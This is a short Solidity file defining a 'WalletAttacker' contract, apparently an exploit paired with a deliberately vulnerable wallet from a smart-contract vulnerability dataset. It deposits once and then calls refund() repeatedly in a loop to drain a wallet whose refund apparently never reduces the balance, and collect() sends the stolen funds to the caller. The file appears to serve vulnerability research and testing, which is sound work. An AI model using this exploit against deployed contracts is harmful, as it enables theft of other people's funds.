pragma solidity ^0.4.24;
import "../dataset/access_control/wallet_02_refund_nosub.sol";

contract WalletAttacker {
    Wallet public wallet;

    constructor(address w) public {
        wallet = Wallet(w);
    }

    function attack(uint256 times) public payable {
        wallet.deposit.value(msg.value)();
        for (uint256 i = 0; i < times; i++) {
            wallet.refund();
        }
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {}
}
